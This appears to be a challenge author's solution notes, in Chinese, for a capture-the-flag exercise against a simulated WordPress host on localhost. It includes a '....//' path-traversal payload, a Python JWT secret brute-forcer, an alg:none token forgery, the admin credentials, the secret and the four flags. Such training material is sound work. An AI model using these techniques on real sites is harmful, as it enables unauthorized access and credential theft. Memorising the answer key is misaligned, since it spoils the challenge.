# 《上線前健檢》出題筆記

本文有完整解法和 Flag。發給同學時，用 `make release-play` 產生的壓縮檔就好。

## 情境

阿哲把部落格搬到新主機，正式切 DNS 前請懂資安的室友從外面試打健檢。首頁先掛了維修公告與舊裁圖，站上留了四個常見的 WordPress 設定問題：入口寫在註解裡、管理者還在用舊密碼、備份外掛的路徑過濾只做一次、內部 API 用可離線爆破的弱密鑰且照 header 的 `alg` 驗簽。

玩家從外部實測這四個漏洞，最後呼叫內部還原 API 拉回 11 月 12 日的快照並領取檢測回條。桌上的舊手機預設上鎖（密碼 `0404` 藏在登入後台後的未公開草稿〈密碼不要用生日〉裡），純屬可選的故事背景層，不開手機也能完整通關。

全部狀態在 `internal/restore/world.go`，檔案在 `internal/restore/vfs.go` 的記憶體樹。`/` 是沙盒邊界，跟真實主機無關。

## 端點

| 方法 | 路徑 | 說明 |
| --- | --- | --- |
| GET | `/` | 公開首頁，被入侵時是竄改版 |
| GET | `/robots.txt` | 列了廢棄的舊入口 `/corner-admin/`（永遠 404） |
| GET | `/wp-json/wp/v2/users` | 沒登入就吐 slug `owen` 與入口提示 |
| GET | `/wp-json/corner/v1/plugins` | 外掛清單，指向 `/wp-admin/backup` |
| GET | `/corner-admin-2023/` | 真正的入口，第一次開會完成第一關 |
| POST | `/wp-login.php` | 第一關後才開，接 `log` 與 `pwd`，成功簽 cookie |
| GET | `/wp-admin/*` | 需要登入，未登入 404，控制台吐一組 viewer JWT |
| GET | `/wp-content/plugins/corner-backup/download.phps` | 外掛原始碼（漏洞說明） |
| GET | `/wp-content/plugins/corner-backup/download.php?file=` | 需登入，單次 `str_replace` 過濾 |
| GET | `/api/internal/status` | 任何權杖可讀，會回新的 viewer token |
| POST | `/api/internal/restore` | 需要 `deployer`，套用 `2023-11-12` |
| GET | `/api/receipt` | 過關後的回條 JSON |

輔助端點：`/api/state`（前端輪詢）、`/api/reset`、`/api/shell`（虛擬 shell）、`/api/try`（請求工具）。

Shell 走的是 `owen` 帳號。`/var/www/corner` 可以 `ls`，但 `wp-config.php(.bak)`、`backups/*`、nginx 設定是 `root:www-data 640`，`cat`、`head`、`tail`、`grep` 與 `sha256sum` 都會回 Permission denied，機密必須從網站端點下載。這也讓第三、四關不能被終端機跳過。

## 答案

帳號 `owen`，密碼 `corner0815`（站名 + 開站日）。備份檔只交代了密鑰規則 `corner-deploy-<4位小寫hex>`（實際密鑰為 `corner-deploy-7f2a`），玩家可用控制台拿到的 `viewer` JWT 離線爆破，或改用 `alg:none`。

```sh
B=http://127.0.0.1:18791
curl -s $B/robots.txt                      # 假入口
curl -s $B/ | grep corner-admin            # 首頁註解裡的真入口
curl -s $B/wp-json/wp/v2/users             # slug=owen
curl -s -c jar $B/corner-admin-2023/ -o /dev/null
curl -s -b jar -d 'log=owen&pwd=corner0815' $B/wp-login.php
curl -s -b jar $B/wp-admin/                # 拿 viewer token

# 第三關：uploads 往上兩層到站台根，再進 backups
curl -s -b jar "$B/wp-content/plugins/corner-backup/download.php?file=....//....//backups/corner.env"

# 第四關路線 A：從 viewer token 離線爆破弱密鑰，再簽 deployer token
python3 - "$VIEWER_TOKEN" <<'PY' > token
import base64, hashlib, hmac, json, sys

head, payload, sig = sys.argv[1].split(".")
msg = f"{head}.{payload}".encode()
want = base64.urlsafe_b64decode(sig + "==")

secret = None
for n in range(0x10000):
    cand = f"corner-deploy-{n:04x}".encode()
    if hmac.compare_digest(hmac.new(cand, msg, hashlib.sha256).digest(), want):
        secret = cand
        break
assert secret, "secret not found"

b = lambda v: base64.urlsafe_b64encode(json.dumps(v).encode()).rstrip(b"=").decode()
h, p = b({"alg": "HS256", "typ": "JWT"}), b({"role": "deployer"})
s = base64.urlsafe_b64encode(hmac.new(secret, f"{h}.{p}".encode(), hashlib.sha256).digest()).rstrip(b"=").decode()
print(f"{h}.{p}.{s}")
PY

# 第四關路線 B：利用 alg:none 不簽章繞過
python3 - <<'PY' > token_none
import base64, json
b = lambda v: base64.urlsafe_b64encode(json.dumps(v).encode()).rstrip(b'=')
print((b({"alg":"none","typ":"JWT"}) + b"." + b({"role":"deployer"}) + b".").decode())
PY

curl -s -X POST -H "Authorization: Bearer $(cat token)" \
  -H 'Content-Type: application/json' -d '{"snapshot":"2023-11-12"}' \
  $B/api/internal/restore
```

兩條路線對應刻意的 A02／A05 缺陷：一條是弱規則密鑰可離線爆破，一條是直接信任未經驗證的 `alg` 標頭。

## 過濾器

```php
$file = str_replace( '../', '', $_GET['file'] );
readfile( $base . $file );
```

`str_replace` 只跑一次且非重複掃描，`....//` 會留下 `../`。`$base` 是 `uploads`，兩層就到站台根目錄。直接寫 `../` 會被吃光，變成相對 `uploads` 的 `backups/...`，所以會 404。

錯誤訊息會印出解析後的路徑，可以拿來校正層數。成功回應不再另外帶 header。

## Flag

- `FLAG{l3ft_th3_k3y_und3r_th3_m4t}`
- `FLAG{y0u_s41d_y0u_w0uld_ch4ng3_1t}`
- `FLAG{0nc3_1s_n3v3r_3n0ugh}`
- `FLAG{h0w_b0r1ng_4nd_5m411}`

固定字串，方便對答案與截圖。第四關同時是回條上的最終 Flag。第三關的旗標只出現在下載到的 `corner.env`，後台 `/wp-admin/api` 要第三關完成後才會顯示。

## 驗證

```sh
go test ./internal/restore
go test -tags=browser ./internal/restore
```

`game_test.go` 用 HTTP client 走完四關（含 HS256、`alg:none`、過期與簽章錯誤），並驗證 shell jail、`/api/try`、重置。`browser_test.go` 用 Playwright 從 3D 書桌操作到印表機回條。
